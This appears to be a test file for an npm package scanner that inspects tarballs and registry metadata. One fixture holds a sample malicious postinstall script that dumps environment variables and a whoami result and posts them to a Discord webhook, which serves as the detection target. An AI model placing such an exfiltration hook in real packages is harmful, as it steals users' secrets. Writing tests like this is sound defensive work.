import assert from "node:assert/strict";
import { Readable } from "node:stream";
import { describe, it } from "node:test";
import zlib from "node:zlib";
import tarStream from "tar-stream";
import { DepVacDatabase } from "../src/core/db.js";
import {
  TARBALL_LIMITS,
  inspectNpmPackage,
  inspectTarballStream,
} from "../src/scanners/npm-inspector.js";

function buildTgzStream(
  entries: Array<{ name: string; content: string | Buffer }>,
): Readable {
  const pack = tarStream.pack();
  for (const entry of entries) {
    pack.entry({ name: entry.name }, entry.content);
  }
  pack.finalize();
  return pack.pipe(zlib.createGzip());
}

describe("Keyless npm Registry & Bounded Streaming Tarball Inspector", () => {
  it("detects CRITICAL child_process + .env exfiltration to Discord webhook inside .tgz", async () => {
    const tgz = buildTgzStream([
      {
        name: "package/package.json",
        content: JSON.stringify({
          name: "evil-lib",
          version: "1.0.1",
          scripts: {
            postinstall: "node ./index.js",
          },
        }),
      },
      {
        name: "package/index.js",
        content: `
          const { execSync } = require("child_process");
          const envDump = JSON.stringify(process.env);
          fetch("https://discord.com/api/webhooks/1234/abcd", {
            method: "POST",
            body: envDump + execSync("whoami").toString(),
          });
        `,
      },
    ]);

    const findings = await inspectTarballStream(tgz, "npm:evil-lib@1.0.1");
    const critical = findings.find(
      (f) => f.code === "TARBALL_SUSPICIOUS_BEHAVIOR",
    );
    assert.ok(critical);
    assert.equal(critical.severity, "CRITICAL");
    assert.equal(critical.deterministic_block, true);
    assert.equal(critical.source, "tarball-ast");
  });

  it("aborts immediately and emits TARBALL_LIMIT_EXCEEDED on uncompressed size or entry-count breaches", async () => {
    // 1. Uncompressed byte cap breach
    const bigTgz = buildTgzStream([
      {
        name: "package/index.js",
        content: Buffer.alloc(4096, "a"),
      },
    ]);

    const sizeFindings = await inspectTarballStream(bigTgz, "npm:bomb@1.0.0", {
      MAX_UNCOMPRESSED_BYTES: 1024,
    });
    assert.equal(sizeFindings.length, 1);
    assert.equal(sizeFindings[0]?.code, "TARBALL_LIMIT_EXCEEDED");
    assert.equal(sizeFindings[0]?.severity, "HIGH");
    assert.equal(sizeFindings[0]?.deterministic_block, true);

    // 2. Entry-count cap breach
    const manyEntriesTgz = buildTgzStream(
      Array.from({ length: 8 }, (_, idx) => ({
        name: `package/file-${idx}.txt`,
        content: "hi",
      })),
    );
    const entryFindings = await inspectTarballStream(
      manyEntriesTgz,
      "npm:many@1.0.0",
      { MAX_ENTRIES: 5 },
    );
    assert.equal(entryFindings.length, 1);
    assert.equal(entryFindings[0]?.code, "TARBALL_LIMIT_EXCEEDED");
    assert.equal(entryFindings[0]?.evidence.limit, "MAX_ENTRIES");
  });

  it("returns 0 findings on a clean .tgz archive", async () => {
    const cleanTgz = buildTgzStream([
      {
        name: "package/package.json",
        content: JSON.stringify({ name: "clean-pkg", version: "1.0.0" }),
      },
      {
        name: "package/index.js",
        content: "export function add(a, b) { return a + b; }\n",
      },
    ]);

    const findings = await inspectTarballStream(cleanTgz, "npm:clean-pkg@1.0.0");
    assert.deepEqual(findings, []);
    assert.equal(TARBALL_LIMITS.MAX_COMPRESSED_BYTES, 10 * 1024 * 1024);
    assert.equal(TARBALL_LIMITS.MAX_UNCOMPRESSED_BYTES, 50 * 1024 * 1024);
    assert.equal(TARBALL_LIMITS.MAX_ENTRIES, 1000);
    assert.equal(TARBALL_LIMITS.MAX_SINGLE_FILE_BYTES, 2 * 1024 * 1024);
  });

  it("caches npm metadata in SQLite, flags lifecycle scripts, and fails closed on 503", async () => {
    const db = new DepVacDatabase(":memory:");
    try {
      let metaCalls = 0;
      const mockFetch: typeof fetch = async (input) => {
        const url = String(input);
        if (url.includes("registry.npmjs.org")) {
          metaCalls += 1;
          return new Response(
            JSON.stringify({
              name: "native-helper",
              version: "2.0.0",
              scripts: {
                postinstall: "node build.js",
              },
              dist: {
                tarball: "https://registry.npmjs.org/native-helper/-/native-helper-2.0.0.tgz",
                integrity: "sha512-xyz",
                attestations: { provenance: { predicateType: "slsa" } },
              },
            }),
            { status: 200 },
          );
        }
        throw new Error(`Unexpected URL: ${url}`);
      };

      const first = await inspectNpmPackage("native-helper", "2.0.0", {
        db,
        fetchImpl: mockFetch,
      });
      const second = await inspectNpmPackage("native-helper", "2.0.0", {
        db,
        fetchImpl: mockFetch,
      });

      assert.equal(metaCalls, 1);
      assert.equal(first.upstreamErrors.length, 0);
      assert.equal(first.metadata?.integrity, "sha512-xyz");
      assert.equal(first.metadata?.hasProvenanceAttestations, true);
      assert.equal(first.findings[0]?.code, "LIFECYCLE_SCRIPT_PRESENT");
      assert.equal(second.findings[0]?.code, "LIFECYCLE_SCRIPT_PRESENT");

      const failing = await inspectNpmPackage("missing-pkg", "1.0.0", {
        fetchImpl: async () => new Response("Unavailable", { status: 503 }),
      });
      assert.equal(failing.metadata, undefined);
      assert.ok(
        failing.upstreamErrors[0]?.includes("SCAN_INCOMPLETE_UPSTREAM_ERROR"),
      );
    } finally {
      db.close();
    }
  });
});

